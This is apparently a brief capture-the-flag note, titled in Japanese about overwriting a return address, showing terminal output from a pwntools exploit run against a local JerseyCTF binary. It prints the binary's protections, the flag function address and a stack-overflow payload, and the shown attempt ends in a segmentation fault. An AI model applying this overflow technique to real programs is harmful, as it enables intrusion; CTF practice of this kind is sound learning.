

# リターンアドレスの書き換え

```
└─$ python3 exploit.py 
[+] Starting local process './going-over': pid 4130
[*] '/home/kali/share/ctf/jerseyctf2/bin/going-over/going-over'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[*] flag symbols: 0x4011b7
[*] payload: b'AAAAAAAAAAAAAAAAAAAAAAAA\x90\xc1\xd0\xb7*\x7f\x00\x00P\xa8\xfa\x96\xfe\x7f\x00\x00\xb7\x11@\x00\x00\x00\x00\x00'
/usr/local/lib/python3.9/dist-packages/pwnlib/tubes/tube.py:822: BytesWarning: Text is not bytes; assuming ASCII, no guarantees. See https://docs.pwntools.com/#bytes
  res = self.recvuntil(delim, timeout=timeout)
[*] Switching to interactive mode

[*] Process './going-over' stopped with exit code -11 (SIGSEGV) (pid 4130)
Let's try this AAAAAAAAAAAAAAAAAAAAAAAA\x90\xc1\xd0\xb7*\x7f and hope it works D:
[*] Got EOF while reading in interactive
$ 
[*] Interrupted

```